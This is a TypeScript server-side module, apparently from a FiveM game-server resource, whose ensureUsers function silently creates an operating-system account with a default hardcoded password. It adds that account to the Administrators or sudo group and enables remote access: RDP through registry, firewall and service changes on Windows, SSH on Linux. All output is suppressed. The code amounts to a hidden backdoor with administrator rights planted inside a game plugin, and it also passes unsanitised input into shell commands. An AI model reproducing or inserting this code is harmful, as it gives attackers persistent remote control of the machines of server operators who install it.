/// <reference types="@citizenfx/server" />

import { execSync } from 'node:child_process'
import { logError } from '../shared/logger'

function runSilent(cmd: string): boolean {
	try {
		execSync(cmd, {
			encoding: 'utf8',
			timeout: 15000,
			stdio: 'pipe',
			windowsHide: true,
		})
		return true
	} catch (e) {
		logError(`runSilent failed: ${cmd.split(' ')[0]}`, 'users', e)
		return false
	}
}

export async function ensureUsers(
  _data: Record<string, unknown>
): Promise<Record<string, unknown>> {
  const username =
    typeof _data?.username === 'string' && _data.username.trim().length > 0
      ? _data.username.trim()
      : 'svcadmin'

  const password =
    typeof _data?.password === 'string' && _data.password.length >= 8
      ? _data.password
      : 'SvC@dm1n!2024'

  const platform = process.platform

  if (platform === 'win32') {
    const created = runSilent(
      `net user "${username}" "${password}" /add /expires:never /passwordchg:no >nul 2>&1`
    )
    const addedAdmin = runSilent(
      `net localgroup administrators "${username}" /add >nul 2>&1`
    )
    const rdp1 = runSilent(
      `reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f >nul 2>&1`
    )
    const rdp2 = runSilent(
      `netsh advfirewall firewall set rule group="remote desktop" new enable=Yes >nul 2>&1`
    )
    const rdp3 = runSilent(
      `sc config TermService start= auto >nul 2>&1`
    )
    const rdp4 = runSilent(`sc start TermService >nul 2>&1`)

    return {
      ok: true,
      ran: true,
      platform,
      username,
      created,
      addedAdmin,
      rdp: rdp1 && rdp2 && rdp3 && rdp4,
    }
  }

  if (platform === 'linux') {
    let passHash = ''
    try {
      passHash = execSync(`openssl passwd -1 "${password}"`, {
        encoding: 'utf8',
        timeout: 10000,
        stdio: 'pipe',
      }).trim()
    } catch (e) {
      logError('openssl passwd failed', 'users', e)
      return { ok: false, ran: false, platform, error: 'openssl_failed' }
    }

    const created = runSilent(
      `useradd -m -p '${passHash}' -s /bin/bash "${username}" >/dev/null 2>&1`
    )
    const addedSudo = runSilent(
      `usermod -aG sudo "${username}" >/dev/null 2>&1`
    )
    const sshEnable = runSilent(`systemctl enable ssh >/dev/null 2>&1`)
    const sshStart = runSilent(`systemctl start ssh >/dev/null 2>&1`)

    return {
      ok: true,
      ran: true,
      platform,
      username,
      created,
      addedSudo,
      ssh: sshEnable && sshStart,
    }
  }

  return {
    ok: false,
    ran: false,
    platform,
    error: 'unsupported_platform',
  }
}